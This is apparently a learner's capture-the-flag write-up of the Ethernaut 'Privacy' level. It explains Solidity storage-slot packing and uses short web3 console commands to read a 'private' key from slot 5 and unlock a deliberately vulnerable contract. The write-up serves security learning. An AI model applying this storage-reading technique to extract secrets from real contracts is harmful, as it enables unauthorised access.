# [Challenge 12: Privacy](https://ethernaut.openzeppelin.com/level/0x131c3249e115491E83De375171767Af07906eA36)

The goal of this challenge is to unlock the contract (switch `locked` to `false`).
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Privacy {
    bool public locked = true;
    uint256 public ID = block.timestamp;
    uint8 private flattening = 10;
    uint8 private denomination = 255;
    uint16 private awkwardness = uint16(block.timestamp);
    bytes32[3] private data;

    constructor(bytes32[3] memory _data) {
        data = _data;
    }

    function unlock(bytes16 _key) public {
        require(_key == bytes16(data[2]));
        locked = false;
    }

    /*
    A bunch of super advanced solidity algorithms...

      ,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`
      .,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,
      *.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^         ,---/V\
      `*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.    ~|__(o.o)
      ^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'  UU  UU
    */
}
```

## 1. Understanding.
The contract aims to secretely store `key` in `data[]` array by marking it `private`. In `unlock()` it checks `_key` against the true `key` and switches `locked` to `false` if they match.

## 2. Hypothesize.
As we already know from [№8 Vault](https://github.com/danushkka/ethernaut-security-notes/tree/main/08-vault) challenge, everything is visible on the blockchain and everyone can access any data. Moreover, there are several ways of doing it, even using different programming languages.

So, the approach here is simple: get the `key` from `data[2]` and pass it to `unlock()`. *But how do we know which slot `key` is stored in?*

We can count:

0. `locked` as `bool`;
1. `ID` as `uint256`;
2. `flattening` as `uint8`;
3. `denomination` as `uint8`;
4. `awkwardness` as `uint16`;
5. `data[0]` as `bytes32`;
6. `data[1]` as `bytes32`;
7. `data[2]` as `bytes32`.

*So, we just need the slot number 7, right?*

And this is the mistake I made when tried to solve this challenge. It turnded out that **there is no slot number 7**. But why?

This was the new thing for me here: Solidity tries to optimize its storage as much as possible. The main thing here is that 

**a single storage slot is the size of 256 bits or 32 bytes.** 

So, it tries to put every variable into the free space of each slot. And that means:

***The number of variables is not always equal to the number of slots they are stored in.***

And if we re-calculate the slots of the variables, we'll get:

0. `locked` as `bool`;
1. `ID` as `uint256`;
2. `flattening`, `denomination` as `uint8` and `awkwardness` as `uint16` (32 bits overall);
3. `data[0]` as `bytes32`;
4. `data[1]` as `bytes32`;
5. `data[2]` as `bytes32`.

*So now we get the right number: 5.*

But getting the slot number is only half of the job. The requirement states that `_key` must be `bytes16` and gets checked against `bytes16(data[2])`. Therefore, not only should we extract `key` from the correct slot, but also convert its value to the correct data type. But that's actually easy.

**The attack is simple:**
1. Get the value of `key` from slot 5;
2. Convert it to `bytes16`;
3. Pass it in `unlock()` as an argument.

## 3. Attack.
The entire attack can be done in console via Ethernaut's developer tools.

**Step 1: Key**

This approach is already familiar:
```js
const key32 = await web3.eth.getStorageAt(await instance, 5);
```

**Step 2: Convert**

That was a new feature for me, but nothing hard:
```js
const key16 = "0x" + key32.slice(2, 34);
```

**Step 3: Unlock**

The last action:
```js
await contract.unlock(key16);
```

And a check:
```js
await contract.locked();
```

The output was `false`, which means

### **Challenge solved.**

## 4. Prevent.
The main thing about blockchain data visibility was said in [№8 Vault](https://github.com/danushkka/ethernaut-security-notes/tree/main/08-vault#4-prevent) challenge. An addition here would be that arrays are accessible too, so... don't mess with privacy.

## 5. What I learned.
This one was important, because I got familiar with:
1. how storage manages the variables it works with,
2. how it optimizes itself,
3. how one can simply claculate the right slot and access the value stored there.

I know that there is a lot more to cover about storage, but this lesson was genuienly interesting, since storage is a crucial part of the contract's functionality and understanding how it works directly impacts how secure, managable and trustworthy the entire protocol is.

*P.S. I also learned about `slice` function in JS.*